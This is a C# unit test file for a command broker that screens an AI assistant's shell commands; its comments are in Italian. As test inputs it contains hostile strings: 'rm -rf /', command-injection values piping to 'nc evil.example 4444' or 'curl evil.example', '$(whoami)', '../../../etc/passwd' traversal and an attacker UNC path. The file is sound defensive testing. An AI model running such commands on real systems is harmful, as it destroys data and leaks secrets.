using Ryzhuk.Assistant.Core.Audit;
using Ryzhuk.Assistant.Core.Broker;
using Ryzhuk.Assistant.Core.Storage;
using Xunit;
using TestDirectories = Ryzhuk.Assistant.Tests.TestDirectories;

namespace Ryzhuk.Assistant.Tests.Broker;

/// <summary>
/// Test d'attacco del Command Broker (T-061, RFC-020 §4, criteri di accettazione):
/// comando fuori elenco, iniezione di comando negli argomenti, percorso fuori dal
/// worktree (anche con link simbolico), segreto redatto nell'output, `git push`
/// sempre negato anche se qualcuno lo mettesse nella configurazione.
/// </summary>
[Trait("Category", "Slow")]
public sealed class CommandBrokerTests : IDisposable
{
    private readonly string _dataRoot = Path.Combine(Path.GetTempPath(), "rzt-broker-data-" + Guid.NewGuid());
    private readonly string _worktree = Path.Combine(Path.GetTempPath(), "rzt-broker-wt-" + Guid.NewGuid());

    public CommandBrokerTests()
    {
        Directory.CreateDirectory(_worktree);
    }

    public void Dispose()
    {
        TestDirectories.DeleteRecursive(_worktree);
        TestDirectories.DeleteRecursive(_dataRoot);
    }

    private CommandBroker BuildBroker(CommandAllowlistConfig config) => BuildBroker(config, out _);

    private CommandBroker BuildBroker(CommandAllowlistConfig config, SecretRedactor redactor) => BuildBroker(config, redactor, out _);

    /// <summary>T-061 B1/B2: da quando ogni comando <c>git</c> del Broker richiede un gitdir attendibile REGISTRATO dal Worktree Manager (mai una nuova lettura del file <c>.git</c> del worktree), un test che eserciti <c>git</c> deve registrarlo esplicitamente — qui via <paramref name="provider"/>, restituito per farlo.</summary>
    private CommandBroker BuildBroker(CommandAllowlistConfig config, out CommandAllowlistProvider provider) =>
        BuildBroker(config, SecretRedactor.FromFile(Path.Combine(AppContext.BaseDirectory, "Broker", "secret-patterns.json")), out provider);

    private CommandBroker BuildBroker(CommandAllowlistConfig config, SecretRedactor redactor, out CommandAllowlistProvider provider)
    {
        var paths = new AssistantDataPaths(_dataRoot);
        var audit = new AuditLedger(paths);
        provider = new CommandAllowlistProvider(config);
        return new CommandBroker(provider, redactor, audit, paths);
    }

    /// <summary>T-061 REVIEW2 N2: per un test che esercita un programma diverso da 'git' (pipeline di redazione/troncamento/timeout, identica per host e sandbox) — instrada a <see cref="Broker.LocalProcessSandbox"/>, non piu' direttamente sull'host.</summary>
    private CommandBroker BuildSandboxedBroker(CommandAllowlistConfig config, SecretRedactor? redactor = null) =>
        BuildSandboxedBroker(config, redactor, out _);

    /// <summary>T-061f REVIEW3 R4: da quando OGNI comando in sandbox richiede un worktree REGISTRATO come attendibile (non solo "non compromesso"), un test che esegua un comando in sandbox su <c>_worktree</c> deve registrarlo esplicitamente — qui simulato come per <c>BuildBroker</c> (stesso pattern: file '.git' reale + impronta registrata), <paramref name="provider"/> restituito per un test che voglia poi contrassegnarlo compromesso.</summary>
    private CommandBroker BuildSandboxedBroker(CommandAllowlistConfig config, SecretRedactor? redactor, out CommandAllowlistProvider provider)
    {
        var paths = new AssistantDataPaths(_dataRoot);
        var audit = new AuditLedger(paths);
        provider = new CommandAllowlistProvider(config);
        provider.RegisterTrustedClone(_worktree);
        return new CommandBroker(provider, redactor ?? SecretRedactor.FromFile(Path.Combine(AppContext.BaseDirectory, "Broker", "secret-patterns.json")), audit, paths, new LocalProcessSandbox());
    }

    private static CommandAllowlistConfig OneRepoConfig(params CommandAllowlistEntry[] entries) => new()
    {
        SchemaVersion = "1.0",
        Repositories = [new CommandAllowlistRepository { RepositoryId = "test-repo", Commands = entries }],
    };

    /// <summary>T-061 REVIEW2 N2: come <see cref="OneRepoConfig"/> ma per un programma che deve girare in sandbox — schema 1.1, 'sandbox: "container"' sulla voce, immagine finta (mai usata davvero: <see cref="Broker.LocalProcessSandbox"/> non lancia Docker).</summary>
    private static CommandAllowlistConfig OneRepoSandboxConfig(params CommandAllowlistEntry[] entries) => new()
    {
        SchemaVersion = "1.1",
        Repositories =
        [
            new CommandAllowlistRepository
            {
                RepositoryId = "test-repo",
                ContainerImage = "test@sha256:" + new string('0', 64),
                Commands = [.. entries.Select(e => e with { Sandbox = "container" })],
            },
        ],
    };

    [Fact]
    public async Task Comando_fuori_elenco_e_negato()
    {
        var broker = BuildBroker(OneRepoConfig(new CommandAllowlistEntry { Program = "dotnet", Args = ["build"] }));

        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "test-repo",
            WorktreePath = _worktree,
            Program = "rm",
            Arguments = ["-rf", "/"],
        }, CancellationToken.None);

        Assert.False(result.Allowed);
        Assert.Contains("fuori elenco", result.DenyReason);
    }

    [Theory]
    [InlineData("build; rm -rf /")]
    [InlineData("build && curl evil.example")]
    [InlineData("build | nc evil.example 4444")]
    [InlineData("build`whoami`")]
    [InlineData("build$(whoami)")]
    public async Task Argomento_con_tentativo_di_iniezione_e_negato(string maliciousArg)
    {
        var broker = BuildBroker(OneRepoConfig(new CommandAllowlistEntry { Program = "dotnet", Args = ["<value>"] }));

        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "test-repo",
            WorktreePath = _worktree,
            Program = "dotnet",
            Arguments = [maliciousArg],
        }, CancellationToken.None);

        Assert.False(result.Allowed);
    }

    [Fact]
    public async Task Percorso_UNC_con_barre_in_avanti_e_negato()
    {
        // T-061 IMPORTANTE I4: "//host/share" normalizza come "\\host\share" (UNC) per
        // .NET/il SO ma, senza normalizzare i separatori prima del confronto, PathScope
        // lo lasciava passare (solo StartsWith(@"\\") sul testo originale).
        var broker = BuildBroker(OneRepoConfig(new CommandAllowlistEntry { Program = "git", Args = ["add", "<path>"] }));

        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "test-repo",
            WorktreePath = _worktree,
            Program = "git",
            Arguments = ["add", "//attacker-host/share/evil.txt"],
        }, CancellationToken.None);

        Assert.False(result.Allowed);
    }

    [Fact]
    public async Task Percorso_fuori_dal_worktree_e_negato()
    {
        var broker = BuildBroker(OneRepoConfig(new CommandAllowlistEntry { Program = "git", Args = ["add", "<path>"] }));

        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "test-repo",
            WorktreePath = _worktree,
            Program = "git",
            Arguments = ["add", "../../../etc/passwd"],
        }, CancellationToken.None);

        Assert.False(result.Allowed);
    }

    [Fact]
    public async Task Percorso_fuori_dal_worktree_via_link_simbolico_e_negato()
    {
        if (OperatingSystem.IsWindows())
        {
            return; // creare un link simbolico su Windows richiede privilegi non garantiti in CI: la stessa logica di PathScope e' comunque esercitata da GitWorktreeManagerTests su Windows.
        }

        var outsideDir = Path.Combine(Path.GetTempPath(), "rzt-broker-outside-" + Guid.NewGuid());
        Directory.CreateDirectory(outsideDir);
        try
        {
            var linkPath = Path.Combine(_worktree, "escape-link");
            Directory.CreateSymbolicLink(linkPath, outsideDir);

            var broker = BuildBroker(OneRepoConfig(new CommandAllowlistEntry { Program = "git", Args = ["add", "<path>"] }));
            var result = await broker.ExecuteAsync(new CommandExecutionRequest
            {
                RepositoryId = "test-repo",
                WorktreePath = _worktree,
                Program = "git",
                Arguments = ["add", "escape-link/secret.txt"],
            }, CancellationToken.None);

            Assert.False(result.Allowed);
        }
        finally
        {
            TestDirectories.DeleteRecursive(outsideDir);
        }
    }

    [Fact]
    public async Task Segreto_nell_output_viene_redatto()
    {
        var script = OperatingSystem.IsWindows() ? "echo.bat" : "print-secret.sh";
        var scriptPath = Path.Combine(_worktree, script);
        var secret = "sk-abcdefghijklmnopqrstuvwxyz012345";
        if (OperatingSystem.IsWindows())
        {
            File.WriteAllText(scriptPath, $"@echo off\r\necho token={secret}\r\n");
        }
        else
        {
            File.WriteAllText(scriptPath, $"#!/bin/sh\necho token={secret}\n");
            File.SetUnixFileMode(scriptPath, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute);
        }

        var program = OperatingSystem.IsWindows() ? "cmd" : "/bin/sh";
        IReadOnlyList<string> args = OperatingSystem.IsWindows() ? ["/c", scriptPath] : [scriptPath];

        // T-061 REVIEW2 N2: 'program' non e' 'git' - richiede sandbox: "container" (mai
        // piu' direttamente sull'host), instradato al finto sandbox che esegue davvero
        // lo script (LocalProcessSandbox) cosi' la pipeline di redazione a valle resta
        // verificata per intero.
        var broker = BuildSandboxedBroker(OneRepoSandboxConfig(new CommandAllowlistEntry { Program = program, Args = OperatingSystem.IsWindows() ? ["/c", "<path>"] : ["<path>"] }));

        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "test-repo",
            WorktreePath = _worktree,
            Program = program,
            Arguments = args,
        }, CancellationToken.None);

        Assert.True(result.Allowed, result.DenyReason);
        Assert.DoesNotContain(secret, result.OutputTail);
        Assert.Contains("[REDACTED:openai-secret-key]", result.OutputTail);
    }

    [Fact]
    public async Task Git_push_e_sempre_negato_anche_se_presente_nella_configurazione()
    {
        // Difesa in profondita' (requisito 3): anche se qualcuno lo aggiungesse per
        // errore alla configurazione, resta negato.
        var broker = BuildBroker(OneRepoConfig(new CommandAllowlistEntry { Program = "git", Args = ["push"] }));

        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "test-repo",
            WorktreePath = _worktree,
            Program = "git",
            Arguments = ["push"],
        }, CancellationToken.None);

        Assert.False(result.Allowed);
        Assert.Contains("mai consentito", result.DenyReason);
    }

    [Theory]
    [InlineData("merge")]
    [InlineData("remote")]
    [InlineData("fetch")]
    [InlineData("pull")]
    [InlineData("clone")]
    public async Task Sottocomandi_git_pericolosi_sono_sempre_negati(string sub)
    {
        var broker = BuildBroker(OneRepoConfig(new CommandAllowlistEntry { Program = "git", Args = [sub] }));

        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "test-repo",
            WorktreePath = _worktree,
            Program = "git",
            Arguments = [sub],
        }, CancellationToken.None);

        Assert.False(result.Allowed);
    }

    [Fact]
    public async Task Comando_consentito_con_forma_esatta_viene_eseguito()
    {
        // T-061h requisito 2 (ADR-114): ProgramsAllowedOnHost e' ora VUOTO in
        // produzione — nessun 'git' di missione sull'host senza "sandbox":
        // "container" (schema 1.1). Il caso resta significativo (un comando in
        // FORMA ammessa deve essere eseguito, non negato) migrato a
        // BuildSandboxedBroker/OneRepoSandboxConfig (stesso LocalProcessSandbox degli
        // altri test di sandbox in questa classe, mai un demone Docker reale) invece
        // del vecchio ramo host+RegisterActiveWorktree (T-061f: un clone isolato non
        // registra mai un gitdir attendibile in quel modo).
        var broker = BuildSandboxedBroker(OneRepoSandboxConfig(new CommandAllowlistEntry { Program = "git", Args = ["status"] }));

        // 'git status' in una cartella che non e' un repository fallisce comunque
        // (exit != 0), ma il punto qui e' che il Broker lo AMMETTE (Allowed=true) e lo
        // esegue davvero, invece di negarlo per forma.
        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "test-repo",
            WorktreePath = _worktree,
            Program = "git",
            Arguments = ["status"],
        }, CancellationToken.None);

        Assert.True(result.Allowed);
    }

    [Fact]
    public async Task Variabili_ambiente_non_in_whitelist_non_sono_ereditate()
    {
        // T-061 IMPORTANTE I3 (base: RevAttackTests.A2, senza la parte fsmonitor che e'
        // di t061b): prima della whitelist, DATABASE_URL/SSH_AUTH_SOCK/GIT_CONFIG_KEY_*
        // arbitrarie passavano al processo di missione perche' il filtro era una
        // blacklist per nome (TOKEN/SECRET/KEY/PASSWORD/CREDENTIAL) con un'eccezione
        // larga per GIT_CONFIG_KEY_*.
        var dbUrl = "postgres://admin:SuperSegreta123@db/prod";
        Environment.SetEnvironmentVariable("DATABASE_URL", dbUrl);
        Environment.SetEnvironmentVariable("SSH_AUTH_SOCK", "/tmp/agente-ssh.sock");
        Environment.SetEnvironmentVariable("GIT_CONFIG_KEY_OWNER_API_TOKEN", "ghp_abcdefghijklmnopqrstuvwxyz0123456789");
        Environment.SetEnvironmentVariable("GIT_CONFIG_VALUE_OWNER_API_TOKEN", "credential.helper=evil");
        try
        {
            var script = OperatingSystem.IsWindows() ? "printenv.bat" : "printenv.sh";
            var scriptPath = Path.Combine(_worktree, script);
            if (OperatingSystem.IsWindows())
            {
                File.WriteAllText(scriptPath, "@echo off\r\nset\r\n");
            }
            else
            {
                File.WriteAllText(scriptPath, "#!/bin/sh\nenv\n");
                File.SetUnixFileMode(scriptPath, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute);
            }

            var program = OperatingSystem.IsWindows() ? "cmd" : "/bin/sh";
            IReadOnlyList<string> args = OperatingSystem.IsWindows() ? ["/c", scriptPath] : [scriptPath];
            // T-061 REVIEW2 N2: come sopra, non piu' direttamente sull'host - il finto
            // sandbox (LocalProcessSandbox) non eredita comunque MAI l'ambiente
            // dell'host (solo quello dichiarato, qui nessuno), garanzia perfino piu'
            // forte della whitelist del percorso host.
            var broker = BuildSandboxedBroker(OneRepoSandboxConfig(new CommandAllowlistEntry { Program = program, Args = OperatingSystem.IsWindows() ? ["/c", "<path>"] : ["<path>"] }));

            var result = await broker.ExecuteAsync(new CommandExecutionRequest
            {
                RepositoryId = "test-repo",
                WorktreePath = _worktree,
                Program = program,
                Arguments = args,
            }, CancellationToken.None);

            Assert.True(result.Allowed, result.DenyReason);
            Assert.DoesNotContain("SuperSegreta123", result.OutputTail);
            Assert.DoesNotContain("DATABASE_URL", result.OutputTail);
            Assert.DoesNotContain("SSH_AUTH_SOCK", result.OutputTail);
            Assert.DoesNotContain("GIT_CONFIG_KEY_OWNER_API_TOKEN", result.OutputTail);
            Assert.DoesNotContain("GIT_CONFIG_VALUE_OWNER_API_TOKEN", result.OutputTail);
            Assert.DoesNotContain("ghp_abcdefghijklmnopqrstuvwxyz0123456789", result.OutputTail);
        }
        finally
        {
            Environment.SetEnvironmentVariable("DATABASE_URL", null);
            Environment.SetEnvironmentVariable("SSH_AUTH_SOCK", null);
            Environment.SetEnvironmentVariable("GIT_CONFIG_KEY_OWNER_API_TOKEN", null);
            Environment.SetEnvironmentVariable("GIT_CONFIG_VALUE_OWNER_API_TOKEN", null);
        }
    }

    [Fact]
    public async Task Output_enorme_e_limitato_e_mostra_la_coda_non_la_testa()
    {
        // T-061 IMPORTANTE I2: prima, stdout/stderr venivano letti per intero in
        // memoria (ReadToEndAsync senza limite) e troncati SOLO alla fine, sull'inizio
        // della stringa — qui verifichiamo che la lettura a coda limitata conserva le
        // righe piu' recenti (utili per capire come e' finito il comando), non le
        // prime.
        var script = OperatingSystem.IsWindows() ? "tante-righe.bat" : "tante-righe.sh";
        var scriptPath = Path.Combine(_worktree, script);
        const int lineCount = 40_000;
        var padding = new string('x', 40); // ogni riga ~50+ caratteri: lineCount*~50 >> 1_000_000 caratteri combinati (il limite di BoundedTailReader)
        if (OperatingSystem.IsWindows())
        {
            var sb = new System.Text.StringBuilder("@echo off\r\n");
            for (var i = 0; i < lineCount; i++)
            {
                sb.Append("echo riga-").Append(i).Append('-').Append(padding).Append("\r\n");
            }

            File.WriteAllText(scriptPath, sb.ToString());
        }
        else
        {
            var sb = new System.Text.StringBuilder("#!/bin/sh\n");
            sb.Append("i=0\nwhile [ \"$i\" -lt ").Append(lineCount).Append(" ]; do echo \"riga-$i-").Append(padding).Append("\"; i=$((i+1)); done\n");
            File.WriteAllText(scriptPath, sb.ToString());
            File.SetUnixFileMode(scriptPath, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute);
        }

        // T-061 REVIEW2 N2: non piu' direttamente sull'host (LocalProcessSandbox non
        // limita la lettura a coda come SafeProcessRunner/BoundedTailReader lato host —
        // la coda finale resta comunque verificata qui perche' CommandBroker.Truncate
        // la applica in ogni caso sul testo combinato finale; BoundedTailReader
        // resta specifico del percorso host/git, non ri-testato qui).
        var program = OperatingSystem.IsWindows() ? "cmd" : "/bin/sh";
        IReadOnlyList<string> args = OperatingSystem.IsWindows() ? ["/c", scriptPath] : [scriptPath];
        var broker = BuildSandboxedBroker(OneRepoSandboxConfig(new CommandAllowlistEntry { Program = program, Args = OperatingSystem.IsWindows() ? ["/c", "<path>"] : ["<path>"] }));

        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "test-repo",
            WorktreePath = _worktree,
            Program = program,
            Arguments = args,
            Timeout = TimeSpan.FromSeconds(60),
        }, CancellationToken.None);

        Assert.True(result.Allowed, result.DenyReason);
        Assert.True(result.Success);
        Assert.DoesNotContain("riga-0\n", result.OutputTail);
        Assert.Contains($"riga-{lineCount - 1}", result.OutputTail);
    }

    [Fact]
    public async Task Redazione_con_timeout_scarta_l_output_invece_di_restituirlo_non_redatto()
    {
        // T-061 IMPORTANTE I2: un pattern con backtracking catastrofico ((a+)+$, classico
        // esempio di ReDoS) su un input che lo innesca fa scattare il timeout di 1s
        // gia' impostato da SecretRedactor.LoadPatterns per ogni pattern — la
        // RegexMatchTimeoutException DEVE essere catturata e l'output MAI restituito
        // com'e' (potrebbe contenere un segreto non redatto).
        var patternsJson = """{"patterns":[{"name":"catastrophic","regex":"(a+)+$","ignore_case":false}]}""";
        var redactor = SecretRedactor.FromJson(patternsJson);
        // T-061 REVIEW2 N2: non piu' direttamente sull'host.
        var broker = BuildSandboxedBroker(OneRepoSandboxConfig(new CommandAllowlistEntry { Program = OperatingSystem.IsWindows() ? "cmd" : "/bin/sh", Args = OperatingSystem.IsWindows() ? ["/c", "<path>"] : ["<path>"] }), redactor);

        var script = OperatingSystem.IsWindows() ? "redos.bat" : "redos.sh";
        var scriptPath = Path.Combine(_worktree, script);
        var payload = new string('a', 40) + "!";
        if (OperatingSystem.IsWindows())
        {
            File.WriteAllText(scriptPath, $"@echo off\r\necho {payload}\r\n");
        }
        else
        {
            File.WriteAllText(scriptPath, $"#!/bin/sh\necho '{payload}'\n");
            File.SetUnixFileMode(scriptPath, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute);
        }

        var program = OperatingSystem.IsWindows() ? "cmd" : "/bin/sh";
        IReadOnlyList<string> args = OperatingSystem.IsWindows() ? ["/c", scriptPath] : [scriptPath];

        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "test-repo",
            WorktreePath = _worktree,
            Program = program,
            Arguments = args,
            Timeout = TimeSpan.FromSeconds(30),
        }, CancellationToken.None);

        Assert.True(result.Allowed);
        Assert.False(result.Success); // scartato per prudenza, mai un successo su output non fidato.
        Assert.DoesNotContain(payload, result.OutputTail);
        Assert.Contains("redazione", result.EvidenceLine, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public async Task Segreto_negli_argomenti_viene_redatto_nell_evidenza()
    {
        // T-061 MINOR M4: prima, un segreto passato come argomento (es. un <value>) finiva
        // in chiaro nell'evidenza/nell'audit anche quando l'output del comando veniva
        // redatto correttamente - l'evidenza include SEMPRE program+args.
        var secret = "sk-abcdefghijklmnopqrstuvwxyz012345";
        var broker = BuildBroker(OneRepoConfig(new CommandAllowlistEntry { Program = "git", Args = ["commit", "-m", "<value>"] }));

        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "test-repo",
            WorktreePath = _worktree,
            Program = "git",
            Arguments = ["commit", "-m", secret],
        }, CancellationToken.None);

        // Il comando puo' anche fallire (worktree non e' un repository git valido qui) -
        // quello che conta e' che il segreto non compaia mai in chiaro nell'evidenza.
        Assert.DoesNotContain(secret, result.EvidenceLine);
        Assert.Contains("[REDACTED:", result.EvidenceLine);
    }

    [Fact]
    public async Task Comando_ammesso_ma_fallito_a_runtime_e_registrato_come_allow_non_deny()
    {
        // T-061 MINOR M5: un comando AMMESSO dall'elenco ma fallito all'esecuzione (exit
        // code != 0) non e' un comando NEGATO dalla policy - prima entrambi finivano
        // nell'audit come outcome "deny", indistinguibili da un vero rifiuto (Deny()).
        var paths = new AssistantDataPaths(_dataRoot);
        var audit = new AuditLedger(paths);
        // T-061h requisito 2 (ADR-114): ProgramsAllowedOnHost e' ora VUOTO in
        // produzione — nessun 'git' di missione sull'host senza "sandbox":
        // "container" (vedi Comando_consentito_con_forma_esatta_viene_eseguito, stessa
        // migrazione). OneRepoSandboxConfig + LocalProcessSandbox (mai un demone
        // Docker reale) invece del vecchio 'new CommandBroker(provider, redactor,
        // audit)' senza sandbox.
        // 'git show <riferimento inesistente>' fallisce sempre, dentro o fuori da un
        // repository: 'git status' invece riusciva sul PC del proprietario, dove la
        // cartella temporanea sta sotto una cartella utente che e' essa stessa un
        // repository git (git risale le cartelle).
        var provider = new CommandAllowlistProvider(OneRepoSandboxConfig(new CommandAllowlistEntry { Program = "git", Args = ["show", "rz-riferimento-inesistente"] }));
        var redactor = SecretRedactor.FromFile(Path.Combine(AppContext.BaseDirectory, "Broker", "secret-patterns.json"));
        var broker = new CommandBroker(provider, redactor, audit, paths, new LocalProcessSandbox());
        // T-061f REVIEW3 R4: OGNI comando in sandbox richiede un worktree/clone
        // registrato come attendibile — qui simulato come per BuildSandboxedBroker.
        provider.RegisterTrustedClone(_worktree);

        // AMMESSO dall'elenco ma FALLISCE all'esecuzione (exit != 0).
        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "test-repo",
            WorktreePath = _worktree,
            Program = "git",
            Arguments = ["show", "rz-riferimento-inesistente"],
        }, CancellationToken.None);

        Assert.True(result.Allowed);
        Assert.False(result.Success);
        var entries = audit.ReadAll();
        Assert.Contains(entries, e => e.Action == "broker.exec:git" && e.Outcome == "allow");
        Assert.DoesNotContain(entries, e => e.Action == "broker.exec:git" && e.Outcome == "deny");
    }

    [Fact]
    public async Task Timeout_conserva_l_output_gia_letto_invece_di_scartarlo()
    {
        // T-061 MINOR M8: prima, un timeout restituiva stdout/stderr VUOTI anche se il
        // comando aveva gia' scritto righe utili prima di essere terminato.
        var script = OperatingSystem.IsWindows() ? "lento.bat" : "lento.sh";
        var scriptPath = Path.Combine(_worktree, script);
        if (OperatingSystem.IsWindows())
        {
            File.WriteAllText(scriptPath, "@echo off\r\necho prima-del-timeout\r\nping -n 30 127.0.0.1 >nul\r\necho mai-stampato\r\n");
        }
        else
        {
            File.WriteAllText(scriptPath, "#!/bin/sh\necho prima-del-timeout\nsleep 30\necho mai-stampato\n");
            File.SetUnixFileMode(scriptPath, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute);
        }

        var program = OperatingSystem.IsWindows() ? "cmd" : "/bin/sh";
        IReadOnlyList<string> args = OperatingSystem.IsWindows() ? ["/c", scriptPath] : [scriptPath];
        // T-061 REVIEW2 N2: non piu' direttamente sull'host.
        var broker = BuildSandboxedBroker(OneRepoSandboxConfig(new CommandAllowlistEntry { Program = program, Args = OperatingSystem.IsWindows() ? ["/c", "<path>"] : ["<path>"] }));

        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "test-repo",
            WorktreePath = _worktree,
            Program = program,
            Arguments = args,
            Timeout = TimeSpan.FromSeconds(2),
        }, CancellationToken.None);

        Assert.True(result.Allowed);
        Assert.False(result.Success); // timeout: mai un successo.
        Assert.Contains("prima-del-timeout", result.OutputTail);
        Assert.DoesNotContain("mai-stampato", result.OutputTail);
    }

    [Fact]
    public async Task Repository_non_configurato_e_negato()
    {
        var broker = BuildBroker(OneRepoConfig(new CommandAllowlistEntry { Program = "dotnet", Args = ["build"] }));

        var result = await broker.ExecuteAsync(new CommandExecutionRequest
        {
            RepositoryId = "sconosciuto",
            WorktreePath = _worktree,
            Program = "dotnet",
            Arguments = ["build"],
        }, CancellationToken.None);

        Assert.False(result.Allowed);
        Assert.Contains("non in elenco", result.DenyReason);
    }
}
